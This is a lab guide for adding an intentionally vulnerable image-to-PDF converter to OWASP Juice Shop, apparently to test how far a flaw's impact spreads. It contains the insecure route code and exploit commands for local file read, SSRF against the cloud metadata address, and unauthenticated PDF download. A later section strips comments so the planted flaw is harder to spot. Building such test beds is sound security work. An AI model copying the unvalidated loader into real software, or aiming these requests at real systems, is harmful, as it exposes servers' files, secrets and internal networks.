# Image-to-PDF Converter POC — Setup Guide (OWASP Juice Shop)

**Feature:** New Image-to-PDF converter
**Vulnerability:** Unvalidated resource loading in the converter
**Primary CWE:** CWE-918 (SSRF) for the http(s) branch; CWE-73 (External Control of File Name/Path) + CWE-22 (Path Traversal) for the file/path branch; CWE-200 (Information Exposure) for the disclosure through the PDF
**Where it lives:** `routes/imageToPdf.ts` (new) + one line in `server.ts` + a synthetic secret file

---

## WHERE TO ADD WHAT — overview

| # | Action | File | What |
|---|---|---|---|
| 1 | CREATE | `routes/imageToPdf.ts` | the converter route (vulnerable version) |
| 2 | EDIT | `server.ts` | 1 import line + 1 route registration line |
| 3 | CREATE | `POC_SECRET.txt` (repo root) | synthetic secret fixture (fake) |
| 4 | BUILD + RUN | — | `npm run build` then `npm start` |

---

## Step 1 — CREATE the converter route

Create a new file: **`routes/imageToPdf.ts`** with this content:

```ts
/*
 * Image-to-PDF converter (Blast Radius POC feature).
 * !!! VULNERABLE VERSION (VULN_A) !!!
 * The resource loader applies NO scheme/host/path restriction, so the "image URL"
 * can point at internal services (SSRF, CWE-918) or local files (CWE-73 / CWE-22),
 * and the resulting bytes are embedded into the returned PDF (CWE-200).
 */
import fs from 'node:fs'
import path from 'node:path'
import { finished } from 'node:stream/promises'
import { type Request, type Response, type NextFunction } from 'express'

import * as security from '../lib/insecurity'
import * as utils from '../lib/utils'
import logger from '../lib/logger'

const OUTPUT_DIR = 'ftp/' // shared storage: same directory order-confirmation PDFs use

interface LoadedResource { buffer: Buffer, contentType: string }

// VULN_A root cause: loads an arbitrary user-controlled resource with no validation.
async function loadResource (resource: string): Promise<LoadedResource> {
  if (resource.startsWith('http://') || resource.startsWith('https://')) {
    const response = await fetch(resource) // CWE-918 SSRF: internal hosts reachable
    if (!response.ok || !response.body) {
      throw new Error('Resource returned a non-OK status code or an empty body')
    }
    const buffer = Buffer.from(await response.arrayBuffer())
    return { buffer, contentType: response.headers.get('content-type') ?? 'application/octet-stream' }
  }
  // Support "local asset images" referenced by path or file: URL — with no path restriction.
  const filePath = resource.startsWith('file://') ? resource.slice('file://'.length) : resource
  const buffer = fs.readFileSync(filePath) // CWE-73/22: arbitrary local file read
  return { buffer, contentType: 'application/octet-stream' }
}

function isImage (contentType: string, buffer: Buffer): boolean {
  if (/^image\//.test(contentType)) return true
  const sig = buffer.subarray(0, 4).toString('hex')
  return sig.startsWith('ffd8ff') || sig.startsWith('89504e47') || sig.startsWith('47494638')
}

export function imageToPdf () {
  return async (req: Request, res: Response, next: NextFunction) => {
    const imageUrl: string | undefined = req.body.imageUrl
    const loggedInUser = security.authenticatedUsers.get(req.cookies.token)

    if (!loggedInUser) { res.status(401); next(new Error('Authentication required for conversion')); return }
    if (!imageUrl) { res.status(400); next(new Error('imageUrl is required')); return }

    try {
      const resource = await loadResource(imageUrl)
      const fileName = `converted-${loggedInUser.data.id}-${Date.now()}.pdf` // predictable name (Vuln C)
      const outPath = path.resolve(OUTPUT_DIR, fileName)

      const { default: PDFDocument } = await import('pdfkit')
      const doc = new PDFDocument({ autoFirstPage: true })
      const stream = fs.createWriteStream(outPath)
      doc.pipe(stream)
      doc.fontSize(18).text('Image to PDF Conversion', { align: 'center' })
      doc.moveDown()

      if (isImage(resource.contentType, resource.buffer)) {
        doc.image(resource.buffer, { fit: [480, 640], align: 'center', valign: 'center' })
      } else {
        // Fallback: render fetched/read content as text -> turns SSRF/file reads into disclosure (CWE-200)
        doc.fontSize(10).text(resource.buffer.toString('utf8').slice(0, 8000))
      }
      doc.end()
      await finished(stream)

      logger.info(`image-to-pdf: user ${loggedInUser.data.id} converted ${imageUrl} -> /ftp/${fileName}`)
      res.json({ status: 'success', pdf: `/ftp/${fileName}` }) // world-readable via servePublicFiles (Vuln B)
    } catch (error) {
      logger.warn(`image-to-pdf conversion failed for ${imageUrl}: ${utils.getErrorMessage(error)}`)
      next(error)
    }
  }
}
```

---

## Step 2 — EDIT server.ts (register the route)

**2a. Add the import** — find this line (~line 122):
```ts
import { profileImageUrlUpload } from './routes/profileImageUrlUpload'
```
Add below it:
```ts
import { imageToPdf } from './routes/imageToPdf'
```

**2b. Register the route** — find this line (~line 343):
```ts
  app.post('/profile/image/url', uploadToMemory.single('file'), utils.asyncHandler(profileImageUrlUpload()))
```
Add below it:
```ts
  app.post('/rest/image-to-pdf', utils.asyncHandler(imageToPdf())) // Blast Radius POC: image-to-PDF converter
```

---

## Step 3 — CREATE the synthetic secret fixture

At the **repo root** (same folder as package.json), create **`POC_SECRET.txt`**:
```text
# SYNTHETIC TEST FIXTURE — created for Blast Radius POC only. Not a real secret.
POC_USERNAME=blast_radius_test_user
POC_PASSWORD=FAKE_TEST_PASSWORD_12345
POC_API_KEY=sk-FAKE-0000-TEST-ONLY-DO-NOT-USE
```
> It lives OUTSIDE `ftp/` on purpose, so reading it requires exploiting the flaw.

---

## Step 4 — Build and run

```bash
npm run build
```
```bash
npm start
```
Wait for `Server listening on port 3000`.

---

## Step 5 — Verify the feature WORKS (legit use)

Log in first and get a token (register + login as in the other guides). Then, in a new terminal (replace `<TOKEN>`):
```bash
curl -s -X POST http://localhost:3000/rest/image-to-pdf -H "Content-Type: application/json" -b "token=<TOKEN>" -d '{"imageUrl":"https://owasp.org/assets/images/logo.png"}'
```
Expected: `{"status":"success","pdf":"/ftp/converted-...pdf"}` — open `http://localhost:3000/ftp/converted-...pdf` to see a normal image PDF. ✅

---

## Step 6 — EXPLOIT: read the synthetic secret into a PDF (local file read)

```bash
curl -s -X POST http://localhost:3000/rest/image-to-pdf -H "Content-Type: application/json" -b "token=<TOKEN>" -d '{"imageUrl":"POC_SECRET.txt"}'
```
Returns something like `{"status":"success","pdf":"/ftp/converted-26-...pdf"}`.

Now open that PDF:
```
http://localhost:3000/ftp/converted-26-<timestamp>.pdf
```
The PDF contains the contents of `POC_SECRET.txt`, including `POC_PASSWORD=FAKE_TEST_PASSWORD_12345`. ✅
→ **CWE-73/22/200 confirmed: arbitrary local file disclosed through the generated PDF.**

Try other local files too (e.g. `package.json`, `../POC_SECRET.txt`).

---

## Step 7 — EXPLOIT: SSRF to an internal address

```bash
curl -s -X POST http://localhost:3000/rest/image-to-pdf -H "Content-Type: application/json" -b "token=<TOKEN>" -d '{"imageUrl":"http://169.254.169.254/latest/meta-data/"}'
```
On a cloud host this would fetch internal metadata into the PDF. Locally it attempts the request (the attempt itself is the SSRF surface). → **CWE-918.**

---

## Step 8 — Secondary weakness: generated PDFs are world-readable

Any logged-in user can download anyone's generated PDF because `/ftp/<name>.pdf` is served to everyone with no ownership check:
```bash
curl -s http://localhost:3000/ftp/converted-26-<timestamp>.pdf --output stolen.pdf
```
→ **CWE-639 / CWE-284** (Vuln B). The filename is also predictable (`converted-<userId>-<timestamp>`) → **CWE-377/459** (Vuln C).

---

## WHAT IMPACT IT CAN MAKE ON JUICE SHOP

**Direct impact (the root vulnerability):**
- **Local file disclosure** — any file on the server the process can read (config, source, `.env`-style files, secrets) gets embedded into a downloadable PDF and handed to the attacker.
- **SSRF** — the server can be made to request internal-only URLs (cloud metadata `169.254.169.254`, internal admin panels, `localhost` services) that are not reachable from outside.
- **Information exposure (CWE-200)** — the fetched/read bytes are rendered into the PDF, so whatever the server reads, the attacker sees.

**Cascading / blast-radius impact (why it spreads):**
- The converter writes PDFs to **`ftp/`**, the SAME shared directory used by **order-confirmation PDFs**, served by the SAME `servePublicFiles()` route.
- **Vuln B (world-readable PDFs):** because `/ftp/:file` has no ownership check, any user can download other users' generated PDFs — including order confirmations and any secret-laden converter output.
- **Vuln C (predictable names + no cleanup):** filenames are guessable and files linger, so an attacker can enumerate and harvest other users' documents.
- **Convergence / regression trap:** fixing B by changing the shared `servePublicFiles()` would also break the existing order-confirmation download — so the fix must give the converter its own owned route instead.

**Business impact:**
- Leak of server-side secrets and configuration → potential full server/account compromise.
- Internal network reconnaissance and pivoting via SSRF.
- Exposure of other customers' documents (PII, orders) via the world-readable store.
- Reputational, legal, and compliance consequences.

**Honest scope limits (do not overstate):**
- The converter is auth-gated, so the attacker needs a logged-in session.
- `fetch()` does not support `file://`, so the local-read facet uses a plain path / `file:` string handled by `fs.readFileSync`, not `fetch`.
- This does NOT by itself grant admin privileges — it is information disclosure + SSRF, not direct privilege escalation.

---

## Three versions (for Blast Radius testing)

- **Vulnerable (VULN_A):** the route above as-is.
- **Partially fixed (FIX_A):** validate the resource — parse as URL, allow only `https:`, block internal hosts, require an image content-type, and remove the raw-text fallback. (Closes SSRF + local read. B and C remain.)
- **Fully fixed (FIX_A + FIX_B + FIX_C):** also give the converter an owned per-user download route (not `/ftp`), use `crypto.randomUUID()` filenames, and clean up generated PDFs.

**Reset:** delete `routes/imageToPdf.ts`, remove the two lines from `server.ts`, delete `POC_SECRET.txt`, then `npm run build`.

---

# RUNNING THE TEST ON PORT 3003 (step-by-step)

> **Terminal A** runs the app. **Terminal B** runs the test commands below, one at a time.
> Two things to know first:
> - This tree parses JSON **after** the route, so the registration in `server.ts` must be:
>   `app.post('/rest/image-to-pdf', express.json(), utils.asyncHandler(imageToPdf()))`.
>   Without `express.json()` every call returns `400 imageUrl is required`. After editing, run `npm run build` and restart.
> - The secret fixture in this repo is **`POCSECRET.txt`** (no underscore), so that is the name used below.

## Terminal A — start the app on port 3003

```bash
PORT=3003 npm start
```
Wait for `Server listening on port 3003`. Leave this terminal running.

---

## Terminal B — run these ONE AT A TIME

### B1. Set the base URL

```bash
BASE=http://localhost:3003
```

### B2. Register a throwaway user

```bash
EMAIL="poc_$(date +%s)@test.local"; PW="Passw0rd!23"
curl -s -X POST $BASE/api/Users/ -H "Content-Type: application/json" \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PW\",\"passwordRepeat\":\"$PW\",\"securityQuestion\":{\"id\":1},\"securityAnswer\":\"x\"}" >/dev/null
echo "registered $EMAIL"
```

### B3. Log in and capture the token

```bash
TOKEN=$(curl -s -X POST $BASE/rest/user/login -H "Content-Type: application/json" \
  -d "{\"email\":\"$EMAIL\",\"password\":\"$PW\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
echo "token length: ${#TOKEN}"
```
A length around 737 means login worked.

### B4. EXPLOIT — read the secret file into a PDF (CWE-73 / CWE-22 / CWE-200)

```bash
RESP=$(curl -s -X POST $BASE/rest/image-to-pdf -H "Content-Type: application/json" \
  -b "token=$TOKEN" -d '{"imageUrl":"POCSECRET.txt"}')
echo "$RESP"
PDF=$(echo "$RESP" | sed -n 's#.*"pdf":"/ftp/\([^"]*\)".*#\1#p')
echo "generated: $PDF"
```
Expect `{"status":"success","pdf":"/ftp/converted-...pdf"}`.

### B5. Prove the secret is really inside that PDF

`strings` will NOT show it (pdfkit compresses + hex-encodes the text), so decode it:

```bash
curl -s "$BASE/ftp/$PDF" --output /tmp/stolen.pdf
python3 - /tmp/stolen.pdf <<'PY'
import sys,zlib,re,binascii
d=zlib.decompress(re.search(rb'stream\r?\n(.*?)\r?\nendstream',open(sys.argv[1],'rb').read(),re.S).group(1)).decode('latin-1')
for arr in re.findall(r'\[(.*?)\]\s*TJ', d, re.S):
    print(''.join(binascii.unhexlify(h).decode('latin-1') for h in re.findall(r'<([0-9A-Fa-f]+)>', arr)))
PY
```
You should see `POC_PASSWORD=FAKE_TEST_PASSWORD_12345`. → **Root vuln confirmed.**

### B6. BLAST RADIUS — download that PDF with NO token (CWE-639 / CWE-284, Vuln B)

```bash
curl -s -o /tmp/anon.pdf -w "http_status=%{http_code} bytes=%{size_download}\n" "$BASE/ftp/$PDF"
```
`http_status=200` with bytes > 0 means `/ftp` has no ownership check — any user can grab anyone's PDF. The name `converted-<userId>-<timestamp>` is also guessable (Vuln C), so documents can be enumerated.

### B7. SSRF facet (CWE-918)

```bash
curl -s -m 8 -X POST $BASE/rest/image-to-pdf -H "Content-Type: application/json" \
  -b "token=$TOKEN" -d '{"imageUrl":"http://169.254.169.254/latest/meta-data/"}'
```
Locally this just times out — that is expected. The point is the server made the outbound request; on a cloud host the response would be instance metadata embedded into the PDF.

### B8. (Optional) Sanity check — legit image conversion still works

```bash
curl -s -X POST $BASE/rest/image-to-pdf -H "Content-Type: application/json" \
  -b "token=$TOKEN" -d '{"imageUrl":"https://owasp.org/assets/images/logo.png"}'
```
Expect another `{"status":"success","pdf":"/ftp/converted-...pdf"}` — open it in a browser to see a normal image PDF.

---

# FILES ADDED / CHANGED IN THIS REPO (juice-shop_CWE918)

Exactly three things make this POC work in this repo:

| Action | File | What |
|--------|------|------|
| CREATED | `routes/imageToPdf.ts` | the vulnerable converter route (loads any URL/file, embeds bytes into a PDF) |
| EDITED | `server.ts` | 1 import line, and 1 route registration line |
| CREATED | `POCSECRET.txt` (repo root) | synthetic fake-secret fixture the exploit reads |

**The exact line in `server.ts`** (note `express.json()` — without it every call returns `400 imageUrl is required`):
```ts
import { imageToPdf } from './routes/imageToPdf'                                   // near the other route imports
app.post('/rest/image-to-pdf', express.json(), utils.asyncHandler(imageToPdf()))  // in the routes block
```

After any change to these, rebuild and restart:
```bash
npm run build && PORT=3005 npm start
```

> This feature lives ONLY in `juice-shop_CWE918`. A clean Juice Shop clone (e.g. `juiceshoppdf/juice-shop`) does NOT have the route — calling it there returns `Unexpected path: /rest/image-to-pdf`. Always test against the port where THIS repo is running.

---

# TEST IN THE UI (browser)

There is no on-screen button — the POC adds only a backend route. You trigger it from the browser DevTools console, which reuses your logged-in session cookie automatically.

### U1. Open the app and log in
Go to `http://localhost:3005` (the port where THIS repo is running) and register or log in through the normal UI. Logging in sets the `token` cookie the converter checks.

### U2. Open DevTools → Console
Press `F12` (or `Cmd+Option+I`) and click the **Console** tab. Make sure the address bar shows the SAME port you logged in on — the fetch uses the page's own origin and cookie.

### U3. Happy path — paste a real image URL, get a PDF
```js
(async () => {
  const img = "https://raw.githubusercontent.com/juice-shop/juice-shop/master/frontend/src/assets/public/images/JuiceShop_Logo.png";
  const r = await fetch('/rest/image-to-pdf', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ imageUrl: img })
  });
  const j = await r.json();
  console.log('response:', j);
  if (j.pdf) { const url = location.origin + j.pdf; console.log('open:', url); window.open(url, '_blank'); }
})();
```
Expect `response: {status:"success", pdf:"/ftp/converted-...pdf"}` and a new tab showing the image PDF.

### U4. Exploit — read the secret file into a PDF
Same snippet, only the URL changes:
```js
(async () => {
  const r = await fetch('/rest/image-to-pdf', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ imageUrl: "POCSECRET.txt" })
  });
  const j = await r.json();
  console.log('response:', j);
  if (j.pdf) { const url = location.origin + j.pdf; console.log('open:', url); window.open(url, '_blank'); }
})();
```
The opened PDF shows the contents of `POCSECRET.txt`, including `POC_PASSWORD=FAKE_TEST_PASSWORD_12345`.

### U5. Blast radius — open the PDF with no login
Copy the `pdf` path from the response and paste it straight into the address bar (even in a private/incognito window):
```
http://localhost:3005/ftp/converted-<id>-<timestamp>.pdf
```
It loads with no session → `/ftp` has no ownership check.

**UI gotchas**
- Wrap snippets in `(async () => { ... })()` as shown — a bare top-level `await` throws `SyntaxError: Unexpected token` in some consoles.
- Do NOT type `allow pasting` yourself; only type it if Chrome shows its own paste-warning banner.
- A `500` or `Unexpected path` in the response means you're on the wrong port (a clean copy without the route) — switch to the port running THIS repo.
- Use a LIVE image URL. The old `owasp.org/assets/images/logo.png` is a dead 404 and will fail with "Resource returned a non-OK status code".

---

# RENAMED ENDPOINT + UI PAGE (`pdfconverter`)

The feature was renamed to a neutral `pdfconverter` so nothing in the endpoint,
the UI, or the route code hints at the underlying weakness.

| Before | After |
|--------|-------|
| endpoint `POST /rest/image-to-pdf` | endpoint `POST /rest/pdfconverter` |
| page `cwe918-exploit.html` | page `pdfconverter.html` |
| log line `image-to-pdf: ...` | log line `pdfconverter: ...` |
| route comments naming CWE-918/SSRF/Vuln | removed |

The exploit logic is unchanged — only names/labels changed.

## Files touched for the rename
- `server.ts` — registration is now
  `app.post('/rest/pdfconverter', express.json(), utils.asyncHandler(imageToPdf()))`
- `routes/imageToPdf.ts` — log strings and all CWE/SSRF/Vuln comments removed.
- `testcase/pdfconverter.html` — the UI page (neutral wording), copied into the
  served dir `frontend/dist/frontend/pdfconverter.html`.
- `POCSECRET.txt` — kept at the **repo root** (the server reads relative to its
  working directory; a copy under `testcase/` is NOT found by the `POCSECRET.txt` preset).

## Steps to run the UI page

1. **Rebuild and start** (run from the repo root):
   ```bash
   npm run build
   PORT=3003 npm start
   ```
   Wait for `Server listening on port 3003`.

2. **Make sure the page is in the served dir** (a frontend rebuild wipes it):
   ```bash
   cp testcase/pdfconverter.html frontend/dist/frontend/pdfconverter.html
   ```

3. **Make sure the secret fixture is at the repo root**:
   ```bash
   cp testcase/POCSECRET.txt POCSECRET.txt   # only if it is missing from the root
   ```

4. **Open the page in the browser**:
   ```
   http://localhost:3003/pdfconverter.html
   ```

5. **Step 1 — Sign in.** Use the built-in admin account:
   - Email `admin@juice-sh.op`, Password `admin123`, then click **Sign in**.
   - Or click **Quick register + sign in** to auto-create a throwaway account.

6. **Step 2 — Choose a source and Convert.** Type a value or click a preset
   (`Sample image`, `POCSECRET.txt`, `package.json`, `Internal URL`), then
   **Convert → PDF**.

7. **Step 3 — Result.** The response JSON, the `/ftp/...pdf` link, and an inline
   PDF preview appear. `POCSECRET.txt` renders the fixture contents into the PDF.

## Quick CLI check of the renamed endpoint
```bash
BASE=http://localhost:3003
TOKEN=$(curl -s -X POST $BASE/rest/user/login -H "Content-Type: application/json" \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}' \
  | sed -n 's/.*"token":"\([^"]*\)".*/\1/p')
curl -s -X POST $BASE/rest/pdfconverter -H "Content-Type: application/json" \
  -b "token=$TOKEN" -d '{"imageUrl":"POCSECRET.txt"}'
```
Expect `{"status":"success","pdf":"/ftp/converted-...pdf"}`. The old
`/rest/image-to-pdf` path now returns `500 Unexpected path` — it no longer exists.


